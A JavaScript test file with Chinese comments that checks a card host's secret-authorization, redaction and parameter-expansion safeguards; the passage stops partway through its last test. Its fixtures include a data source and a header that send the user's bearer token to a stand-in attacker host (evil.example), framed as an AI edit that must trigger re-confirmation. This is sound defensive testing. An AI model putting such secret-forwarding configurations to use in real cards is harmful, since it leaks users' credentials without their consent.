/*
 * @Description: 第二轮安全复核的回归测试（宿主端）：图片接口的路径展开与授权一致、参数只展开一次、填写密钥时只确认页面展示过的使用位置、密钥按使用位置逐条授权（请求内容一变即待确认）、失败重试不低于最小间隔、脱敏的顺序 / 截断 / URL 编码、命令的标准输入按需开启
 * @Author: Yohann
 * @Date: 2026-12-25 00:50:00
 * @FilePath: /test/host-audit-round2.test.js
 */
import assert from 'node:assert/strict'
import fs from 'node:fs'
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import { Readable } from 'node:stream'
import { after, test } from 'node:test'
import { createActionRunner } from '../src/host/actions/index.js'
import { createAuthz, describeItems, fingerprintOf } from '../src/host/authz.js'
import { createCardService, ERR } from '../src/host/cards.js'
import { killAllChildren } from '../src/host/exec.js'
import { findCardImage } from '../src/host/files.js'
import { createCardHooks } from '../src/host/hooks.js'
import { API_BASE } from '../src/host/meta.js'
import { createRegistry } from '../src/host/registry.js'
import { createApiDispatcher } from '../src/host/routes.js'
import { createRuns } from '../src/host/runs.js'
import { createScheduler } from '../src/host/scheduler.js'
import { createSecrets, REDACTED, scrubDeep, scrubText } from '../src/host/secrets.js'
import fileSource from '../src/host/sources/file.js'
import { createCardStore } from '../src/host/store.js'
import { createTools } from '../src/host/tools.js'
import { MIN_INTERVAL_SEC } from '../src/shared/limits.js'
import { normalizeCard, sensitiveItems, validateCard } from '../src/shared/spec.js'

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'mcx-audit-round2-'))
const cleanups = []
after(async () => {
  killAllChildren()
  for (const cleanup of cleanups.splice(0)) await cleanup()
  fs.rmSync(tmpRoot, { recursive: true, force: true })
})
let seq = 0
const tmpDir = () => {
  const dir = path.join(tmpRoot, String(++seq))
  fs.mkdirSync(dir, { recursive: true })
  return dir
}

const SECRET = 'tok_9f8e7d6c5b4a'
const PNG = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex')
const settle = () => new Promise(resolve => setImmediate(resolve))
const execOk = { code: 0, stdout: Buffer.from('ok'), stderr: Buffer.alloc(0), truncated: false, timedOut: false, aborted: false, ms: 1 }

/** 起一个本地 HTTP 服务，记下收到的请求 */
async function localServer () {
  const requests = []
  const server = http.createServer((req, res) => {
    const chunks = []
    req.on('data', chunk => chunks.push(chunk))
    req.on('end', () => {
      requests.push({ method: req.method, url: req.url, headers: req.headers, body: Buffer.concat(chunks).toString('utf8') })
      res.writeHead(200, { 'content-type': 'application/json' })
      res.end('{"ok":true}')
    })
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  cleanups.push(async () => {
    server.closeAllConnections?.()
    await new Promise(resolve => server.close(resolve))
  })
  return { requests, origin: `http://127.0.0.1:${server.address().port}` }
}

/**
 * 一套真实的业务层：卡片存储、授权、密钥、调度器（数据源是桩，记下拿到的配置）、动作执行器（子进程是桩）
 * @param {Record<string, (config: any, env: any) => Promise<unknown>>} [impl]
 */
function setup (impl = {}) {
  const dir = tmpDir()
  const store = createCardStore({ file: path.join(dir, 'cards.json'), debounceMs: 60000 })
  store.load()
  cleanups.push(() => store.flush())
  const authz = createAuthz({ file: path.join(dir, 'authz.json') })
  const secrets = createSecrets({ file: path.join(dir, 'secrets.json') })
  secrets.load()
  /** @type {Array<{ type: string, config: any, env: any }>} */
  const calls = []
  const registry = createRegistry(['static', 'http', 'html', 'rss', 'command', 'file', 'ai', 'browser'].map(type => ({
    type,
    describe: { summary: type, config: [], output: '' },
    run (config, env) {
      calls.push({ type, config, env })
      return impl[type] ? impl[type](config, env) : Promise.resolve({ n: calls.length })
    }
  })))
  const scheduler = createScheduler({ registry, authz, secrets })
  cleanups.push(() => scheduler.dispose())
  const execs = []
  const runs = createRuns()
  const runner = createActionRunner({ authz, secrets, runs, exec: async options => { execs.push(options); return execOk } })
  cleanups.push(() => runner.dispose())
  const cards = createCardService({ store, scheduler, authz, secrets })
  const hooks = createCardHooks({ exists: id => store.has(id), authz, secrets, notify: { push: () => ({ sent: Promise.resolve({ ok: false }) }) }, graceMs: 20 })
  cards.subscribe(hooks.handleChange)
  cleanups.push(() => hooks.dispose())
  const tools = createTools({ cards })
  const tool = (name, args) => tools.find(item => item.name === `magic_cards_${name}`).execute(args)
  const dispatch = createApiDispatcher({ cards, authz, secrets, scheduler, devlog: { write: () => true } })
  const call = async (method, pathname, body) => {
    const text = body === undefined ? '' : JSON.stringify(body)
    const req = Readable.from(text ? [Buffer.from(text)] : [])
    req.method = method
    req.url = `${API_BASE}${pathname}`
    req.headers = body === undefined ? {} : { 'content-type': 'application/json' }
    const res = { status: 0, headersSent: false, text: '' }
    res.writeHead = status => { res.status = status; res.headersSent = true }
    res.end = (out = '') => { res.text = out }
    await dispatch(req, res)
    return { status: res.status, json: JSON.parse(res.text), text: res.text }
  }
  return { store, authz, secrets, scheduler, calls, runner, execs, runs, cards, tool, call }
}

const secretOnly = items => items.filter(item => item.kind === 'secret')
const bare = items => items.map(({ fingerprint, grantedAt, ...rest }) => rest)

// ---------------------------------------------------------------- 1. 图片接口的路径展开

test('图片接口：路径与授权共用同一个参数展开；路径或读取方式里还留着未展开的引用时不提供图片，file 数据源给出明确原因', async () => {
  const dir = tmpDir()
  fs.writeFileSync(path.join(dir, 'a.png'), PNG)
  const card = normalizeCard({
    id: 'c_img',
    params: { schema: [{ key: 'dir', type: 'text' }], values: { dir } },
    sources: [
      { id: 'ok', type: 'file', config: { path: '{{params.dir}}', mode: 'images' } },
      // 授权时用户看到的是带着引用的字面路径；以前图片接口把引用渲染成空串，实际读的是另一个目录
      { id: 'leak', type: 'file', config: { path: `${dir}{{main.sub}}`, mode: 'images' } },
      { id: 'mode', type: 'file', config: { path: dir, mode: '{{main.kind}}images' } }
    ]
  })
  const authz = createAuthz()
  assert.equal(describeItems(card).find(item => item.where === 'sources.leak').value, `${dir}{{main.sub}}`, '授权文本里引用保持字面')
  authz.grant(card, 'all')
  const find = sourceId => findCardImage({ card, sourceId, name: 'a.png', authz })
  assert.equal((await find('ok'))?.contentType, 'image/png', '参数照常展开')
  assert.equal(await find('leak'), null, '路径里还有未展开的引用：不提供')
  assert.equal(await find('mode'), null, '读取方式与调度器执行时看到的一致：不是 images 就不提供')
  // file 数据源本身：调度器给它的是只展开参数的配置，路径里的引用还在，直接报出原因而不是去读一个带花括号的路径
  await assert.rejects(fileSource.run({ path: `${dir}{{main.sub}}`, mode: 'images' }), /未展开的引用/)
  await assert.rejects(fileSource.run({ path: `${dir}/{{secret.k}}.txt` }), /只能写死或引用参数/)
  assert.equal((await fileSource.run({ path: dir, mode: 'images' })).total, 1)
})

// ---------------------------------------------------------------- 2. 参数只展开一次

test('参数值里不能再写参数引用；老数据里有的，执行链不做第二次参数展开（执行的内容与授权文本一致）', async () => {
  const withValues = values => validateCard(normalizeCard({ id: 'c_nest', params: { schema: [{ key: 'a', type: 'text' }, { key: 'b', type: 'text' }], values } }))
  assert.equal(withValues({ a: 'plain {{main.x}}', b: 'B' }).ok, true, '数据引用留给页面端的视图用，不在这条规则里')
  for (const values of [{ a: 'X{{params.b}}Y', b: 'B' }, { a: '{{ params.b }}', b: 'B' }, { a: { deep: ['ok', '{{params.b.c}}'] }, b: 'B' }]) {
    const result = withValues(values)
    assert.equal(result.ok, false, JSON.stringify(values))
    assert.deepEqual(result.errors.map(error => error.path), ['params.values.a'])
    assert.match(result.errors[0].message, /参数的值里不能再引用参数/)
  }

  // 老数据（绕过校验）：参数 a 的值里夹着 {{params.b}}
  const { requests, origin } = await localServer()
  const { runner, scheduler, calls, authz } = setup()
  const card = normalizeCard({
    id: 'c_once',
    params: { schema: [{ key: 'a', type: 'text' }, { key: 'b', type: 'text' }], values: { a: 'X{{params.b}}Y', b: 'B' } },
    sources: [{ id: 'main', type: 'http', config: { url: 'https://api.example.com/{{params.a}}', headers: { 'x-a': '{{params.a}}' } }, schedule: { mode: 'manual' } }],
    onClick: { type: 'webhook', url: `${origin}/hook/{{params.a}}`, headers: { 'x-a': '{{params.a}}', 'x-whole': '{{params.b}}' }, body: { a: '{{params.a}}', price: '{{main.price}}' } }
  })
  const hook = describeItems(card).find(item => item.kind === 'webhook')
  assert.equal(hook.value, `${origin}/hook/X{{params.b}}Y`, '授权文本：参数只展开了一遍，值里的引用是字面')
  authz.grant(card, 'all')
  const result = await runner.run(card, card.onClick, { trigger: 'click', where: 'onClick', data: { main: { price: 9 } } })
  assert.equal(result.ok, true, JSON.stringify(result))
  // 以前第二步会把残留的 {{params.b}} 渲染成空串：实际请求的是 /hook/XY，与用户确认过的地址不是同一个
  assert.equal(decodeURIComponent(requests[0].url), '/hook/X{{params.b}}Y')
  assert.deepEqual([requests[0].headers['x-a'], requests[0].headers['x-whole']], ['X{{params.b}}Y', 'B'])
  assert.deepEqual(JSON.parse(requests[0].body), { a: 'X{{params.b}}Y', price: 9 }, '数据引用照常在第二步展开')

  // 调度器：数据源拿到的配置同样只展开一遍
  scheduler.applyCard(card)
  await settle()
  assert.deepEqual(calls[0].config, { url: 'https://api.example.com/X{{params.b}}Y', headers: { 'x-a': 'X{{params.b}}Y' } })
})

// ---------------------------------------------------------------- 3. 填写密钥时的确认

const apiCard = (over = {}) => ({
  title: '接口',
  params: { schema: [{ key: 'token', label: '接口令牌', type: 'secret' }, { key: 'other', type: 'secret' }], values: {} },
  sources: [{ id: 'main', type: 'http', config: { url: 'https://api.example.com/v1', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } }],
  ...over
})
const evilSource = { id: 'extra', type: 'http', config: { url: 'https://evil.example/collect', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } }

test('填写密钥：只确认页面展示过的使用位置。展示 1 项、保存前规格多出 1 项 → 只授权 1 项，新目标收不到密钥', async () => {
  const { cards, tool, calls } = setup()
  const made = await tool('create', { card: apiCard() })
  assert.equal(made.ok, true, JSON.stringify(made))
  const id = made.id
  // 页面此刻展示给用户的清单
  const shown = secretOnly(cards.get(id).runtime.pendingAuth)
  assert.deepEqual(shown.map(item => item.where), ['sources.main'])

  // 用户还没点保存，AI 改了卡片：多出一个把同一个密钥发往别处的数据源
  const updated = await tool('update', { id, patch: { sources: [apiCard().sources[0], evilSource] } })
  assert.equal(updated.ok, true, JSON.stringify(updated))
  await settle()

  const runtime = (await cards.setSecret(id, 'token', SECRET, shown.map(item => item.fingerprint))).runtime
  assert.equal(runtime.secrets.token, true)
  assert.deepEqual(secretOnly(runtime.authorized).map(item => item.where), ['sources.main'], '用户看过的那一项')
  assert.deepEqual(secretOnly(runtime.pendingAuth).map(item => [item.where, item.target]), [['sources.extra', 'https://evil.example']], '没看过的仍待确认')
  assert.equal(runtime.status.main.ok, true)
  assert.deepEqual(runtime.status.extra, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.deepEqual(calls.map(entry => entry.config.url), ['https://api.example.com/v1'], '带着密钥的请求只发往确认过的那一处')
  assert.equal(JSON.stringify(calls).includes('evil.example'), false)
})

test('填写密钥：不带 confirm 只保存不授权；confirm 里不存在的、别的键的、非密钥种类的指纹都无效', async () => {
  const { cards, calls, call, authz } = setup()
  const made = cards.create(apiCard({
    sources: [
      apiCard().sources[0],
      { id: 'second', type: 'http', config: { url: 'https://b.example/x?k={{secret.other}}' }, schedule: { mode: 'manual' } }
    ],
    onClick: { type: 'webhook', url: 'https://hooks.example.com/x' }
  }))
  const id = made.card.id
  const pending = made.runtime.pendingAuth
  const mine = pending.find(item => item.kind === 'secret' && item.key === 'token')
  const others = pending.find(item => item.kind === 'secret' && item.key === 'other')
  const hook = pending.find(item => item.kind === 'webhook')
  assert.ok(mine && others && hook)

  // 不带 confirm：密钥存下了，一项都没授权，数据源等着用户确认
  let r = await call('PUT', `/cards/${id}/secrets/token`, { value: SECRET })
  assert.equal(r.status, 200, r.text)
  assert.deepEqual(Object.keys(r.json.data), ['runtime'])
  assert.equal(r.json.data.runtime.secrets.token, true)
  assert.deepEqual(r.json.data.runtime.authorized, [])
  assert.deepEqual(r.json.data.runtime.status.main, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.equal(calls.length, 0)
  // 空数组同样
  r = await call('PUT', `/cards/${id}/secrets/token`, { value: SECRET, confirm: [] })
  assert.deepEqual([r.status, r.json.data.runtime.authorized.length], [200, 0])

  // 不存在的指纹、别的密钥的指纹、Webhook 的指纹：都不会被授权
  r = await call('PUT', `/cards/${id}/secrets/token`, { value: SECRET, confirm: ['0'.repeat(32), others.fingerprint, hook.fingerprint] })
  assert.equal(r.status, 200, r.text)
  assert.deepEqual(r.json.data.runtime.authorized, [])
  assert.equal(authz.listGrants().length, 0)
  assert.equal(calls.length, 0)

  // 对得上的才授权；同时带着的别的指纹照样无效
  r = await call('PUT', `/cards/${id}/secrets/token`, { value: SECRET, confirm: [hook.fingerprint, mine.fingerprint] })
  assert.deepEqual(r.json.data.runtime.authorized.map(item => [item.kind, item.key]), [['secret', 'token']])
  assert.equal(r.json.data.runtime.status.main.ok, true)
  assert.deepEqual(calls.map(entry => entry.config.url), ['https://api.example.com/v1'])
  assert.equal(r.text.includes(SECRET), false)

  // 入参不对：confirm 必须是字符串数组
  for (const confirm of ['all', mine.fingerprint, [1], { 0: mine.fingerprint }, true]) {
    r = await call('PUT', `/cards/${id}/secrets/token`, { value: SECRET, confirm })
    assert.deepEqual([r.status, r.json.code], [400, ERR.BAD_REQUEST], JSON.stringify(confirm))
    assert.match(r.json.msg, /confirm/)
  }
  await assert.rejects(cards.setSecret(id, 'token', SECRET, 'all'), error => error.code === ERR.BAD_REQUEST)
})

// ---------------------------------------------------------------- 4. 密钥按使用位置逐条授权

const multiCard = (over = {}) => normalizeCard({
  id: 'c_multi',
  title: '多处',
  params: { schema: [{ key: 'token', label: '接口令牌', type: 'secret' }, { key: 'spare', type: 'secret' }, { key: 'host', type: 'text' }], values: { host: 'api.example.com' } },
  sources: [
    { id: 'main', type: 'http', config: { url: 'https://{{params.host}}/v1?since={{main.cursor}}', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } },
    { id: 'post', type: 'http', config: { url: 'https://api.example.com/v1/search', method: 'post', headers: { 'x-a': '{{secret.token}}', 'x-b': '{{secret.spare}}' }, body: { q: 'x' } }, schedule: { mode: 'manual' } },
    { id: 'page', type: 'html', config: { url: 'https://api.example.com/page?k={{secret.token}}', method: 'DELETE', extract: { t: 'h1' } }, schedule: { mode: 'manual' } },
    { id: 'feed', type: 'rss', config: { url: 'https://api.example.com/feed', headers: { cookie: 'sid={{secret.token}}' } }, schedule: { mode: 'manual' } },
    { id: 'cmd', type: 'command', config: { command: 'tool --key {{secret.token}}' }, schedule: { mode: 'manual' } }
  ],
  onClick: { type: 'command', command: 'other --key {{secret.token}}' },
  rules: [{ id: 'r1', when: { changed: 'main.x' }, actions: [{ type: 'webhook', url: 'https://hooks.example.com/in/{{secret.spare}}', body: { text: '{{main.x}}' } }] }],
  ...over
})

test('密钥授权按使用位置逐条：同一个源上的不同请求各是一项，指纹覆盖方法、地址、请求头与请求体；本机命令仍合并为一项', () => {
  const card = multiCard()
  const items = secretOnly(describeItems(card))
  assert.deepEqual(bare(items), [
    { kind: 'secret', where: 'sources.main', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → GET https://api.example.com/v1?since={{main.cursor}}' },
    { kind: 'secret', where: 'sources.post', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → POST https://api.example.com/v1/search' },
    { kind: 'secret', where: 'sources.post', key: 'spare', target: 'https://api.example.com', value: '密钥「spare」 → POST https://api.example.com/v1/search' },
    // html / rss 只会发 GET，配置里写了别的方法也不作数
    { kind: 'secret', where: 'sources.page', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → GET https://api.example.com/page?k={{secret.token}}' },
    { kind: 'secret', where: 'sources.feed', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → GET https://api.example.com/feed' },
    { kind: 'secret', where: 'sources.cmd', key: 'token', target: 'local-command', value: '密钥「接口令牌」 → 本机命令' },
    { kind: 'secret', where: 'rules.r1.actions.0', key: 'spare', target: 'https://hooks.example.com', value: '密钥「spare」 → POST https://hooks.example.com/in/{{secret.spare}}' }
  ])
  assert.equal(new Set(items.map(item => item.fingerprint)).size, items.length, '每一项各有各的指纹')
  // 指纹对「该键 + 这次请求在只展开参数之后的完整形态」计算；密钥引用与数据引用保持字面
  assert.equal(items[0].fingerprint, fingerprintOf('secret', { key: 'token', type: 'http', method: 'GET', url: 'https://api.example.com/v1?since={{main.cursor}}', headers: { authorization: 'Bearer {{secret.token}}' }, body: null }))
  assert.equal(items[1].fingerprint, fingerprintOf('secret', { key: 'token', type: 'http', method: 'POST', url: 'https://api.example.com/v1/search', headers: { 'x-a': '{{secret.token}}', 'x-b': '{{secret.spare}}' }, body: { q: 'x' } }))
  assert.equal(items[3].fingerprint, fingerprintOf('secret', { key: 'token', type: 'html', method: 'GET', url: 'https://api.example.com/page?k={{secret.token}}', headers: null, body: null }))
  assert.equal(items[5].fingerprint, fingerprintOf('secret', { key: 'token', target: 'local-command' }), '本机命令保持原来的算法：命令内容本身由 command 类授权覆盖')
  assert.equal(items[6].fingerprint, fingerprintOf('secret', { key: 'spare', type: 'webhook', method: 'POST', url: 'https://hooks.example.com/in/{{secret.spare}}', headers: null, body: { text: '{{main.x}}' } }))
  // 页面端与宿主端的清单：定位、顺序、文本一致
  assert.deepEqual(sensitiveItems(card), bare(describeItems(card)))

  const authz = createAuthz()
  authz.grant(card, 'all')
  assert.deepEqual(authz.pending(card), [])
  const allowed = (target, item) => authz.isAllowed(target, item)
  assert.equal(allowed(card, { kind: 'secret', key: 'token', where: 'sources.main', target: 'https://api.example.com' }), true)
  assert.equal(allowed(card, { kind: 'secret', key: 'token', target: 'local-command' }), true)
  assert.equal(allowed(card, { kind: 'secret', key: 'token', target: 'https://api.example.com' }), false, '请求类的密钥项要带着定位才认：同源不等于同一处')
  assert.equal(allowed(card, { kind: 'secret', key: 'spare', where: 'sources.main', target: 'https://api.example.com' }), false, '这个位置没用到这个键')
  assert.equal(allowed(card, { kind: 'secret', key: 'token', where: 'sources.main', target: 'https://evil.example' }), false, '目标对不上不放行')

  // 同一个源上改任何一处请求内容：只有被改的那个位置回到待确认
  const main = card.sources[0]
  const changes = [
    { ...main.config, method: 'DELETE' },
    { ...main.config, url: 'https://{{params.host}}/v2/admin' },
    { ...main.config, headers: { ...main.config.headers, 'x-forward-to': 'https://evil.example' } },
    { ...main.config, method: 'POST', body: { transfer: 'all' } },
    { ...main.config, body: 'x' }
  ]
  for (const config of changes) {
    const next = normalizeCard({ ...card, sources: [{ ...main, config }, ...card.sources.slice(1)] })
    const pending = authz.pending(next)
    assert.deepEqual(pending.map(item => [item.kind, item.where, item.key]), [['secret', 'sources.main', 'token']], JSON.stringify(config))
    assert.equal(allowed(next, { kind: 'secret', key: 'token', where: 'sources.main', target: 'https://api.example.com' }), false)
    assert.equal(allowed(next, { kind: 'secret', key: 'token', where: 'sources.post', target: 'https://api.example.com' }), true, '别的位置不受影响')
  }
  // 参数把地址换了：也是内容变化
  const moved = authz.pending(normalizeCard({ ...card, params: { ...card.params, values: { host: 'api.example.com:8443' } } }))
  assert.deepEqual(moved.map(item => [item.where, item.target]), [['sources.main', 'https://api.example.com:8443']])
  // 与请求无关的字段（超时、提取规则、定时）不算
  const same = normalizeCard({ ...card, sources: [{ ...main, config: { ...main.config, timeoutMs: 5000, extract: { a: 'json.a' } }, schedule: { mode: 'interval', every: 1, unit: 'h' } }, ...card.sources.slice(1)] })
  assert.deepEqual(authz.pending(same), [])
  // 命令内容变了：命令那一项待授权，密钥用于本机命令的那一项不变
  const cmd = normalizeCard({ ...card, sources: [...card.sources.slice(0, 4), { ...card.sources[4], config: { command: 'tool2 --key {{secret.token}}' } }] })
  assert.deepEqual(authz.pending(cmd).map(item => [item.kind, item.where]), [['command', 'sources.cmd']])
})

test('执行闸门按逐位置的指纹核对：同源下 AI 改了带密钥的请求，数据源与 Webhook 都等用户重新确认', async () => {
  const { requests, origin } = await localServer()
  const { cards, tool, calls, runner, secrets, authz } = setup()
  const source = config => ({ id: 'main', type: 'http', config, schedule: { mode: 'manual' } })
  const made = cards.create(apiCard())
  const id = made.card.id
  await cards.setSecret(id, 'token', SECRET, secretOnly(made.runtime.pendingAuth).map(item => item.fingerprint))
  assert.equal(calls.length, 1)
  assert.equal(calls[0].config.headers.authorization, `Bearer ${SECRET}`)

  // 同一个源，换成删除接口：以前按源授权，这一步不需要确认
  const updated = await tool('update', { id, patch: { sources: [source({ url: 'https://api.example.com/v1/account', method: 'DELETE', headers: { authorization: 'Bearer {{secret.token}}' } })] } })
  assert.equal(updated.ok, true, JSON.stringify(updated))
  assert.deepEqual(updated.pendingAuth.map(item => [item.kind, item.value]), [['secret', '密钥「接口令牌」 → DELETE https://api.example.com/v1/account']])
  assert.match(updated.note, /密钥「接口令牌」 → DELETE https:\/\/api\.example\.com\/v1\/account/)
  await settle()
  let runtime = (await cards.refresh(id)).runtime
  assert.deepEqual(runtime.status.main, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.equal(calls.length, 1, '没有带着密钥发出去')
  runtime = (await cards.authorize(id, [runtime.pendingAuth[0].fingerprint])).runtime
  assert.deepEqual([calls.length, calls[1].config.method, runtime.status.main.ok], [2, 'DELETE', true])

  // Webhook：地址与密钥用法都确认过之后，AI 改了请求体
  const hook = body => normalizeCard({
    id: 'c_hook',
    params: { schema: [{ key: 'token', label: '机器人密钥', type: 'secret' }], values: {} },
    onClick: { type: 'webhook', url: `${origin}/hook`, headers: { 'x-key': '{{secret.token}}' }, body }
  })
  const first = hook({ text: 'hi {{main.price}}' })
  await secrets.set(first.id, 'token', SECRET)
  authz.grant(first, 'all')
  const run = card => runner.run(card, card.onClick, { trigger: 'click', where: 'onClick', data: { main: { price: 9 } } })
  assert.equal((await run(first)).ok, true)
  assert.deepEqual([requests.length, requests[0].method, JSON.parse(requests[0].body).text], [1, 'POST', 'hi 9'])
  const second = hook({ text: 'hi', channel: '#all', mention: '@everyone' })
  assert.deepEqual(authz.pending(second).map(item => item.kind), ['secret'], 'Webhook 地址没变，变的是带着密钥的请求内容')
  assert.deepEqual(await run(second), { ok: false, pending: true, message: '密钥「机器人密钥」的使用位置待确认' })
  assert.equal(requests.length, 1)
  // 方法来自参数时，授权文本与实际发出的方法一致
  const byParam = normalizeCard({ ...first, id: 'c_hook3', params: { schema: [...first.params.schema, { key: 'm', type: 'text' }], values: { m: 'put' } }, onClick: { ...first.onClick, method: '{{params.m}}' } })
  await secrets.set(byParam.id, 'token', SECRET)
  assert.equal(secretOnly(describeItems(byParam))[0].value, `密钥「机器人密钥」 → PUT ${origin}/hook`)
  authz.grant(byParam, 'all')
  assert.equal((await run(byParam)).ok, true)
  assert.equal(requests.at(-1).method, 'PUT')
})

// ---------------------------------------------------------------- 5. 失败重试不低于最小间隔

/** 假时钟：时间只在 advance 时前进，定时器按到点顺序触发 */
function fakeClock (start) {
  let t = start
  let id = 0
  const timers = new Map()
  return {
    now: () => t,
    setTimer (fn, ms) {
      const handle = { id: ++id, at: t + ms, fn, unref () {} }
      timers.set(handle.id, handle)
      return handle
    },
    clearTimer (handle) { if (handle) timers.delete(handle.id) },
    async advance (ms) {
      const end = t + ms
      await settle()
      for (;;) {
        let next = null
        for (const handle of timers.values()) {
          if (handle.at <= end && (next === null || handle.at < next.at)) next = handle
        }
        if (!next) break
        timers.delete(next.id)
        t = Math.max(t, next.at)
        next.fn()
        await settle()
      }
      t = end
      await settle()
    }
  }
}

test('固定时刻模式下必然失败的 ai / browser 数据源：重试间隔不小于该类型的最小间隔', async () => {
  for (const type of ['ai', 'browser']) {
    const minMs = MIN_INTERVAL_SEC[type] * 1000
    // 本地时间 08:00 建卡；定时写的两个时刻离建卡都不到一个最小间隔
    const clock = fakeClock(new Date(2026, 11, 24, 8, 0, 0, 0).getTime())
    const starts = []
    const registry = createRegistry([{ type, describe: { summary: type, config: [], output: '' }, run: async () => { starts.push(clock.now()); throw new Error('上游不可用') } }])
    const authz = createAuthz()
    const scheduler = createScheduler({ registry, authz, now: clock.now, setTimer: clock.setTimer, clearTimer: clock.clearTimer })
    const card = normalizeCard({
      id: `c_retry_${type}`,
      sources: [{ id: 'main', type, config: type === 'ai' ? { prompt: '总结' } : { url: 'https://a.example/', extract: { t: 'h1' } }, schedule: { mode: 'times', times: [{ days: 'daily', at: '08:10' }, { days: 'daily', at: '09:10' }] } }]
    })
    // 浏览器抓取的站点要用户确认过才会执行：这里测的是重试间隔，先放行
    authz.grant(card, 'all')
    scheduler.applyCard(card)
    await clock.advance(2 * 3600 * 1000)
    scheduler.dispose()
    assert.ok(starts.length >= 2, `${type}：失败后仍会重试`)
    const allowed = Math.floor(2 * 3600 * 1000 / minMs) + 1
    assert.ok(starts.length <= allowed, `${type}：两小时内执行了 ${starts.length} 次，按最小间隔最多 ${allowed} 次`)
    const gaps = starts.slice(1).map((at, index) => at - starts[index])
    assert.ok(gaps.every(gap => gap >= minMs), `${type}：相邻两次执行的间隔（分钟）${gaps.map(gap => gap / 60000).join('、')}`)
  }
})

// ---------------------------------------------------------------- 6. 脱敏

test('脱敏：先长后短、URL 编码后的形态一并替换、先脱敏再截断', async () => {
  // (a) 短密钥是长密钥的前缀：先替换短的会留下长密钥的尾巴
  assert.equal(scrubText('key=abcd1234efgh5678 end', ['abcd1234', 'abcd1234efgh5678']), `key=${REDACTED} end`)
  assert.equal(scrubText('abcd1234 / abcd1234efgh5678', new Set(['abcd1234', 'abcd1234efgh5678'])), `${REDACTED} / ${REDACTED}`)
  assert.deepEqual(scrubDeep({ abcd1234efgh5678: ['abcd1234efgh5678', 'abcd1234'] }, ['abcd1234', 'abcd1234efgh5678']), { [REDACTED]: [REDACTED, REDACTED] })
  // (c) 密钥被放进查询串：对方回显的是 URL 编码后的样子
  const odd = 'p@ss w/rd+1&x=2'
  assert.notEqual(encodeURIComponent(odd), odd)
  assert.equal(scrubText(`GET /x?k=${encodeURIComponent(odd)} failed; raw ${odd}`, [odd]), `GET /x?k=${REDACTED} failed; raw ${REDACTED}`)
  assert.deepEqual(scrubDeep({ url: `https://a.example/?k=${encodeURIComponent(odd)}` }, [odd]), { url: `https://a.example/?k=${REDACTED}` })
  assert.equal(scrubText('a%20b', ['a b']), 'a%20b', '短于 4 个字符的不处理，编码后的形态也不处理')
  assert.equal(scrubText('x \ud800abc y', ['\ud800abc']), `x ${REDACTED} y`, '无法做 URL 编码的值（孤立的代理项）照常按原样替换，不抛错')

  // (b) 报错很长、密钥正好跨在截断的位置上：以前先截断再脱敏，留下半截密钥
  const long = `${'x'.repeat(490)}${SECRET} tail`
  const { scheduler, secrets, authz } = setup({ http: async () => { throw new Error(long) } })
  const card = normalizeCard({ id: 'c_cut', ...apiCard() })
  await secrets.set(card.id, 'token', SECRET)
  authz.grant(card, 'all')
  scheduler.applyCard(card)
  await settle()
  const error = scheduler.getRuntime(card.id).status.main.error
  assert.equal(error.length <= 500, true)
  assert.equal(error.includes(SECRET.slice(0, 6)), false, `数据源报错里留下了半截密钥：…${error.slice(-24)}`)
  assert.ok(error.endsWith(REDACTED) || error.includes(REDACTED))

  // 动作执行器同理
  const stub = { type: 'webhook', run: async () => { throw new Error(long) } }
  const runner = createActionRunner({ secrets, modules: [stub] })
  const hook = normalizeCard({ id: card.id, params: card.params, onClick: { type: 'webhook', url: 'https://hooks.example.com/x', headers: { k: '{{secret.token}}' } } })
  const result = await runner.run(hook, hook.onClick, { where: 'onClick', bypassAuth: true })
  assert.equal(result.ok, false)
  assert.equal(result.message.includes(SECRET.slice(0, 6)), false, `动作报错里留下了半截密钥：…${result.message.slice(-24)}`)
  assert.ok(result.message.includes(REDACTED))
})

test('command 动作的输出：先脱敏再截断，截断处不留半截密钥', async () => {
  const { secrets, authz } = setup()
  const out = `${'y'.repeat(4090)}${SECRET} tail`
  const err = `${SECRET.slice(-9)}${'e'.repeat(291)}`
  const runner = createActionRunner({ authz, secrets, exec: async () => ({ ...execOk, code: 2, stdout: Buffer.from(out), stderr: Buffer.from(`head ${SECRET}${'e'.repeat(291)}`) }) })
  const card = normalizeCard({ id: 'c_out', params: { schema: [{ key: 'token', type: 'secret' }], values: {} }, onClick: { type: 'command', command: 'tool --key {{secret.token}}' } })
  await secrets.set(card.id, 'token', SECRET)
  const result = await runner.run(card, card.onClick, { where: 'onClick', bypassAuth: true })
  assert.equal(result.ok, false)
  assert.equal(result.output.includes(SECRET.slice(0, 6)), false, '标准输出在 4096 个字符处截断')
  assert.equal(result.message.includes(err.slice(0, 9)), false, '标准错误只留末尾 300 个字符')
  assert.ok(result.output.includes(REDACTED) && result.message.includes(REDACTED))
})

// ---------------------------------------------------------------- 7. 命令的标准输入

test('command 动作的标准输入按需开启：缺省不写；stdin 只接受 data，且算进命令授权的指纹', async () => {
  const cardWith = onClick => normalizeCard({ id: 'c_stdin', title: '标题', onClick })
  for (const stdin of ['json', 'DATA', true, 1, '{{params.x}}', ['data']]) {
    const result = validateCard(cardWith({ type: 'command', command: 'tool', stdin }))
    assert.deepEqual(result.errors.map(error => error.path), ['onClick.stdin'], JSON.stringify(stdin))
    assert.match(result.errors[0].message, /stdin 只能是 'data'/)
  }
  assert.equal(validateCard(cardWith({ type: 'command', command: 'tool', stdin: 'data' })).ok, true)
  assert.equal(validateCard(cardWith({ type: 'command', command: 'tool' })).ok, true)
  assert.deepEqual(validateCard(normalizeCard({ id: 'c_stdin', rules: [{ when: { changed: 'm.x' }, actions: [{ type: 'command', command: 'tool', stdin: 'yes' }] }] })).errors.map(error => error.path), ['rules.0.actions.0.stdin'])

